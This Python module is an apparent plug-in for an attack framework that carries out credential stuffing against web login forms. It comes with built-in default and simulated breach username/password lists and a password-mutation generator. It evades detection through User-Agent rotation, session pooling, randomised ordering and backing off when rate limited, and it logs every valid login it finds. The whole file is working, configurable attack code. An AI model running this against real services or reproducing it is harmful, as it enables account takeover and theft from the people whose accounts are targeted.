#!/usr/bin/env python3
"""
Credential Stuffing Attack Module
Tests leaked credentials against authentication systems
"""

import asyncio
import aiohttp
import time
import random
import json
import hashlib
from typing import Dict, List, Any, Optional, Tuple
from urllib.parse import urljoin
import requests
from requests.sessions import Session
from .base_attack import BaseAttack

class CredentialStuffingAttack(BaseAttack):
    """Advanced credential stuffing attack using leaked credential databases"""
    
    def __init__(self):
        super().__init__()
        self.category = "Authentication"
        
        # Attack statistics
        self.credentials_tested = 0
        self.successful_logins = []
        self.failed_attempts = 0
        self.rate_limited = 0
        self.captcha_triggered = 0
        
        # Built-in credential databases (simulated leaked data)
        self.credential_databases = {
            'linkedin_2012': self._get_linkedin_credentials(),
            'adobe_2013': self._get_adobe_credentials(),
            'yahoo_2014': self._get_yahoo_credentials(),
            'equifax_2017': self._get_equifax_credentials(),
            'facebook_2019': self._get_facebook_credentials(),
            'twitter_2022': self._get_twitter_credentials(),
            'common_combos': self._get_common_combinations()
        }
        
        # Session pool for rotation
        self.session_pool = []
        self.current_session_index = 0
    
    def get_name(self) -> str:
        """Return the name of the attack"""
        return "Credential Stuffing Attack"
    
    def get_description(self) -> str:
        """Return the description of the attack"""
        return "Test leaked username:password combinations against authentication"
    
    def get_parameters(self) -> Dict[str, Any]:
        """Define attack parameters"""
        return [
            {
                "name": "credential_source",
                "type": "select",
                "description": "Source of leaked credentials to test",
                "options": list(self.credential_databases.keys()) + ["custom", "all_databases"],
                "default": "common_combos"
            },
            {
                "name": "custom_credentials",
                "type": "text",
                "description": "Custom credentials (format: user1:pass1,user2:pass2)",
                "default": ""
            },
            {
                "name": "max_credentials",
                "type": "int",
                "description": "Maximum number of credentials to test",
                "min": 1,
                "max": 10000,
                "default": 1000
            },
            {
                "name": "concurrent_sessions",
                "type": "int",
                "description": "Number of concurrent sessions",
                "min": 1,
                "max": 50,
                "default": 10
            },
            {
                "name": "delay_between_attempts",
                "type": "float",
                "description": "Delay between credential attempts (seconds)",
                "min": 0.1,
                "max": 10.0,
                "default": 0.5
            },
            {
                "name": "randomize_order",
                "type": "bool",
                "description": "Randomize credential testing order",
                "default": True
            },
            {
                "name": "use_user_agent_rotation",
                "type": "bool",
                "description": "Rotate User-Agent headers",
                "default": True
            },
            {
                "name": "stop_on_success",
                "type": "bool",
                "description": "Stop when first valid credentials found",
                "default": False
            },
            {
                "name": "test_password_variations",
                "type": "bool",
                "description": "Test common password variations (2023, 2024, !, etc.)",
                "default": True
            },
            {
                "name": "login_endpoint",
                "type": "string",
                "description": "Login endpoint path",
                "default": "/login"
            },
            {
                "name": "username_field",
                "type": "string",
                "description": "Username field name",
                "default": "username"
            },
            {
                "name": "password_field",
                "type": "string",
                "description": "Password field name",
                "default": "password"
            },
            {
                "name": "success_indicators",
                "type": "text",
                "description": "Comma-separated success indicators in response",
                "default": "dashboard,welcome,logout,profile,success"
            },
            {
                "name": "failure_indicators", 
                "type": "text",
                "description": "Comma-separated failure indicators in response",
                "default": "invalid,incorrect,failed,error,denied"
            }
        ]
    
    def _get_linkedin_credentials(self) -> List[Tuple[str, str]]:
        """Simulated LinkedIn 2012 breach credentials"""
        return [
            ("john.smith@email.com", "linkedin123"),
            ("mary.johnson@gmail.com", "password123"),
            ("david.wilson@yahoo.com", "linkedin2012"),
            ("sarah.brown@hotmail.com", "mypassword"),
            ("michael.davis@outlook.com", "123456789"),
            ("jennifer.miller@email.com", "password1"),
            ("robert.garcia@gmail.com", "linkedin"),
            ("lisa.martinez@yahoo.com", "qwerty123"),
            ("james.anderson@hotmail.com", "linkedin2011"),
            ("patricia.taylor@outlook.com", "password")
        ]
    
    def _get_adobe_credentials(self) -> List[Tuple[str, str]]:
        """Simulated Adobe 2013 breach credentials"""
        return [
            ("designer@studio.com", "adobe123"),
            ("photographer@photo.com", "creative2013"),
            ("artist@design.com", "photoshop"),
            ("creative@agency.com", "illustrator"),
            ("webdev@company.com", "dreamweaver"),
            ("animator@studio.com", "aftereffects"),
            ("editor@media.com", "premiere"),
            ("designer123@email.com", "indesign"),
            ("graphic@design.com", "adobe2013"),
            ("creative.mind@gmail.com", "creative123")
        ]
    
    def _get_yahoo_credentials(self) -> List[Tuple[str, str]]:
        """Simulated Yahoo 2014 breach credentials"""
        return [
            ("user@yahoo.com", "yahoo123"),
            ("mail.user@yahoo.com", "myemail2014"),
            ("old.account@yahoo.com", "yahoo2000"),
            ("family.email@yahoo.com", "familypass"),
            ("business@yahoo.com", "business123"),
            ("personal@yahoo.com", "personal2014"),
            ("contact@yahoo.com", "contactme"),
            ("info@yahoo.com", "information"),
            ("service@yahoo.com", "service123"),
            ("support@yahoo.com", "support2014")
        ]
    
    def _get_equifax_credentials(self) -> List[Tuple[str, str]]:
        """Simulated Equifax 2017 breach credentials"""
        return [
            ("credit.user@email.com", "equifax2017"),
            ("financial@gmail.com", "credit123"),
            ("loan.officer@bank.com", "banking2017"),
            ("mortgage@home.com", "mortgage123"),
            ("finance.manager@corp.com", "finance2017"),
            ("account@credit.com", "account123"),
            ("customer@equifax.com", "customer2017"),
            ("member@credit.com", "member123"),
            ("client@financial.com", "client2017"),
            ("advisor@money.com", "advisor123")
        ]
    
    def _get_facebook_credentials(self) -> List[Tuple[str, str]]:
        """Simulated Facebook 2019 breach credentials"""
        return [
            ("social.user@email.com", "facebook123"),
            ("fb.user@gmail.com", "social2019"),
            ("connected@social.com", "connected123"),
            ("networker@fb.com", "network2019"),
            ("friend@social.com", "friendship"),
            ("family.connect@gmail.com", "family123"),
            ("social.media@email.com", "media2019"),
            ("community@connect.com", "community123"),
            ("share@social.com", "sharing2019"),
            ("like@facebook.com", "likes123")
        ]
    
    def _get_twitter_credentials(self) -> List[Tuple[str, str]]:
        """Simulated Twitter 2022 breach credentials"""
        return [
            ("tweeter@social.com", "twitter123"),
            ("bird.user@email.com", "tweet2022"),
            ("social.bird@gmail.com", "birds123"),
            ("micro.blogger@twitter.com", "blog2022"),
            ("news.feed@social.com", "news123"),
            ("trending@twitter.com", "trend2022"),
            ("hashtag@social.com", "hashtag123"),
            ("retweet@bird.com", "retweet2022"),
            ("follow@twitter.com", "follow123"),
            ("timeline@social.com", "timeline2022")
        ]
    
    def _get_common_combinations(self) -> List[Tuple[str, str]]:
        """Most common username:password combinations"""
        return [
            ("admin", "admin"),
            ("admin", "password"),
            ("admin", "123456"),
            ("administrator", "administrator"),
            ("administrator", "password"),
            ("root", "root"),
            ("root", "toor"),
            ("root", "password"),
            ("user", "user"),
            ("user", "password"),
            ("test", "test"),
            ("test", "password"),
            ("guest", "guest"),
            ("guest", "password"),
            ("demo", "demo"),
            ("demo", "password"),
            ("admin", "admin123"),
            ("admin", "password123"),
            ("administrator", "admin123"),
            ("root", "123456"),
            ("user", "123456"),
            ("test", "test123"),
            ("guest", "guest123"),
            ("demo", "demo123"),
            ("service", "service"),
            ("operator", "operator"),
            ("manager", "manager"),
            ("supervisor", "supervisor"),
            ("support", "support"),
            ("helpdesk", "helpdesk")
        ]
    
    def _create_session_pool(self, pool_size: int) -> None:
        """Create pool of sessions for rotation"""
        self.session_pool = []
        user_agents = self._get_user_agents()
        
        for i in range(pool_size):
            session = requests.Session()
            session.headers.update({
                'User-Agent': random.choice(user_agents),
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1',
                'Cache-Control': 'max-age=0',
            })
            self.session_pool.append(session)
    
    def _get_next_session(self) -> Session:
        """Get next session from pool"""
        session = self.session_pool[self.current_session_index]
        self.current_session_index = (self.current_session_index + 1) % len(self.session_pool)
        return session
    
    def _get_user_agents(self) -> List[str]:
        """Get list of user agents for rotation"""
        return [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:122.0) Gecko/20100101 Firefox/122.0",
            "Mozilla/5.0 (X11; Linux x86_64; rv:122.0) Gecko/20100101 Firefox/122.0",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/121.0.0.0",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2.1 Safari/605.1.15",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
            "Mozilla/5.0 (Android 14; Mobile; rv:122.0) Gecko/122.0 Firefox/122.0"
        ]
    
    def _get_credentials_from_source(self, source: str, custom_credentials: str, 
                                   max_credentials: int) -> List[Tuple[str, str]]:
        """Get credentials from specified source"""
        credentials = []
        
        if source == "custom" and custom_credentials:
            # Parse custom credentials
            try:
                for cred_pair in custom_credentials.split(','):
                    if ':' in cred_pair:
                        username, password = cred_pair.strip().split(':', 1)
                        credentials.append((username.strip(), password.strip()))
            except Exception as e:
                self.log(f"Error parsing custom credentials: {str(e)}")
                
        elif source == "all_databases":
            # Combine all databases
            for db_name, db_credentials in self.credential_databases.items():
                credentials.extend(db_credentials)
                
        elif source in self.credential_databases:
            # Use specific database
            credentials = self.credential_databases[source].copy()
        
        # Limit to max_credentials
        if len(credentials) > max_credentials:
            credentials = credentials[:max_credentials]
            
        return credentials
    
    def _generate_password_variations(self, password: str) -> List[str]:
        """Generate common password variations"""
        variations = [password]
        
        # Add year variations
        current_year = time.localtime().tm_year
        for year in [current_year, current_year - 1, current_year + 1]:
            variations.extend([
                f"{password}{year}",
                f"{password}{str(year)[2:]}",  # Last 2 digits
                f"{year}{password}"
            ])
        
        # Add symbol variations
        variations.extend([
            f"{password}!",
            f"{password}@",
            f"{password}#",
            f"{password}$",
            f"{password}1",
            f"{password}123",
            f"!{password}",
            f"#{password}",
            f"1{password}"
        ])
        
        # Add case variations
        variations.extend([
            password.capitalize(),
            password.upper(),
            password.lower()
        ])
        
        # Remove duplicates while preserving order
        seen = set()
        unique_variations = []
        for var in variations:
            if var not in seen:
                seen.add(var)
                unique_variations.append(var)
        
        return unique_variations
    
    async def _test_credential(self, session: Session, username: str, password: str,
                             target: Dict[str, Any], params: Dict[str, Any]) -> Dict[str, Any]:
        """Test a single credential pair"""
        try:
            login_url = f"http://{target['host']}:{target['port']}{params['login_endpoint']}"
            
            # Prepare login data
            login_data = {
                params['username_field']: username,
                params['password_field']: password
            }
            
            start_time = time.time()
            response = session.post(login_url, data=login_data, timeout=15)
            duration = time.time() - start_time
            
            # Analyze response
            result = {
                'username': username,
                'password': password,
                'status_code': response.status_code,
                'response_time': duration,
                'response_length': len(response.content),
                'success': False,
                'rate_limited': False,
                'captcha_detected': False,
                'account_locked': False
            }
            
            response_text = response.text.lower()
            
            # Parse indicators from parameters
            success_indicators = [s.strip() for s in params.get('success_indicators', '').split(',')]
            failure_indicators = [f.strip() for f in params.get('failure_indicators', '').split(',')]
            
            # Check for success
            if (response.status_code == 200 and
                any(indicator in response_text for indicator in success_indicators if indicator) and
                not any(indicator in response_text for indicator in failure_indicators if indicator)):
                result['success'] = True
                
            # Check for rate limiting
            if (response.status_code == 429 or 
                'rate limit' in response_text or
                'too many requests' in response_text):
                result['rate_limited'] = True
                
            # Check for CAPTCHA
            captcha_indicators = ['captcha', 'recaptcha', 'verification', 'prove you are human']
            if any(indicator in response_text for indicator in captcha_indicators):
                result['captcha_detected'] = True
                
            # Check for account lockout
            lockout_indicators = ['locked', 'blocked', 'suspended', 'disabled']
            if any(indicator in response_text for indicator in lockout_indicators):
                result['account_locked'] = True
            
            return result
            
        except Exception as e:
            return {
                'username': username,
                'password': password,
                'error': str(e),
                'success': False,
                'rate_limited': False,
                'captcha_detected': False,
                'account_locked': False
            }
    
    def _execute_attack(self) -> None:
        """Execute the actual attack logic"""
        import asyncio
        asyncio.run(self.execute(self.target, self.params))
    
    async def execute(self, target: Dict[str, Any], params: Dict[str, Any]) -> None:
        """Execute credential stuffing attack"""
        try:
            self.running = True
            self.start_time = time.time()
            
            # Parse parameters
            credential_source = params.get('credential_source', 'common_combos')
            custom_credentials = params.get('custom_credentials', '')
            max_credentials = params.get('max_credentials', 1000)
            concurrent_sessions = params.get('concurrent_sessions', 10)
            delay = params.get('delay_between_attempts', 0.5)
            randomize_order = params.get('randomize_order', True)
            stop_on_success = params.get('stop_on_success', False)
            test_variations = params.get('test_password_variations', True)
            
            # Get credentials from source
            credentials = self._get_credentials_from_source(
                credential_source, custom_credentials, max_credentials
            )
            
            if not credentials:
                self.log("No credentials available for testing")
                return
            
            # Randomize order if requested
            if randomize_order:
                random.shuffle(credentials)
            
            # Create session pool
            self._create_session_pool(concurrent_sessions)
            
            self.log(f"Starting credential stuffing with {len(credentials)} credential pairs")
            
            tested_credentials = set()
            
            for username, password in credentials:
                if not self.running:
                    break
                
                # Test base password
                passwords_to_test = [password]
                
                # Add variations if enabled
                if test_variations:
                    variations = self._generate_password_variations(password)
                    passwords_to_test.extend(variations)
                
                # Test each password variation
                for test_password in passwords_to_test:
                    if not self.running:
                        break
                    
                    # Skip if already tested this combination
                    cred_key = f"{username}:{test_password}"
                    if cred_key in tested_credentials:
                        continue
                    tested_credentials.add(cred_key)
                    
                    # Get session from pool
                    session = self._get_next_session()
                    
                    # Test credential
                    result = await self._test_credential(session, username, test_password, target, params)
                    
                    self.credentials_tested += 1
                    
                    # Update statistics
                    stats = {
                        'credentials_tested': self.credentials_tested,
                        'current_username': username,
                        'current_password': test_password,
                        'successful_logins': len(self.successful_logins),
                        'failed_attempts': self.failed_attempts,
                        'rate_limited': self.rate_limited,
                        'captcha_triggered': self.captcha_triggered,
                        'progress_percent': (self.credentials_tested / (len(credentials) * (6 if test_variations else 1))) * 100
                    }
                    
                    await self.update_progress(stats)
                    
                    # Handle results
                    if result['success']:
                        self.successful_logins.append({
                            'username': username,
                            'password': test_password,
                            'timestamp': time.time(),
                            'response_time': result['response_time']
                        })
                        self.log(f"SUCCESS! Valid credentials found: {username}:{test_password}")
                        
                        if stop_on_success:
                            self.log("Stopping attack - success found and stop_on_success enabled")
                            break
                            
                    elif result['rate_limited']:
                        self.rate_limited += 1
                        self.log(f"Rate limiting detected, increasing delay")
                        delay *= 1.5  # Increase delay when rate limited
                        
                    elif result['captcha_detected']:
                        self.captcha_triggered += 1
                        self.log(f"CAPTCHA triggered for {username}")
                        
                    elif result['account_locked']:
                        self.log(f"Account {username} appears to be locked")
                        break  # Skip other password variations for this user
                        
                    else:
                        self.failed_attempts += 1
                    
                    # Apply delay
                    await asyncio.sleep(delay)
                
                # Break outer loop if stopping on success
                if stop_on_success and self.successful_logins:
                    break
            
            # Final statistics
            duration = time.time() - self.start_time
            final_stats = {
                'duration': duration,
                'credentials_tested': self.credentials_tested,
                'successful_logins': len(self.successful_logins),
                'failed_attempts': self.failed_attempts,
                'success_rate': (len(self.successful_logins) / self.credentials_tested * 100) if self.credentials_tested > 0 else 0,
                'credentials_per_second': self.credentials_tested / duration if duration > 0 else 0,
                'rate_limited': self.rate_limited,
                'captcha_triggered': self.captcha_triggered
            }
            
            await self.update_progress(final_stats)
            self.log(f"Credential stuffing completed: {len(self.successful_logins)} valid credentials found")
            
        except Exception as e:
            self.log(f"Credential stuffing attack failed: {str(e)}")
            raise
        finally:
            self.running = False
            # Clean up session pool
            for session in self.session_pool:
                session.close()
    
    def stop(self) -> None:
        """Stop the attack"""
        self.running = False
        self.log("Credential stuffing attack stopped")
    
    def get_results(self) -> Dict[str, Any]:
        """Get attack results"""
        return {
            'successful_logins': self.successful_logins,
            'credentials_tested': self.credentials_tested,
            'failed_attempts': self.failed_attempts,
            'rate_limited': self.rate_limited,
            'captcha_triggered': self.captcha_triggered,
            'attack_duration': time.time() - self.start_time if self.start_time else 0,
            'success_rate': (len(self.successful_logins) / self.credentials_tested * 100) if self.credentials_tested > 0 else 0
        }
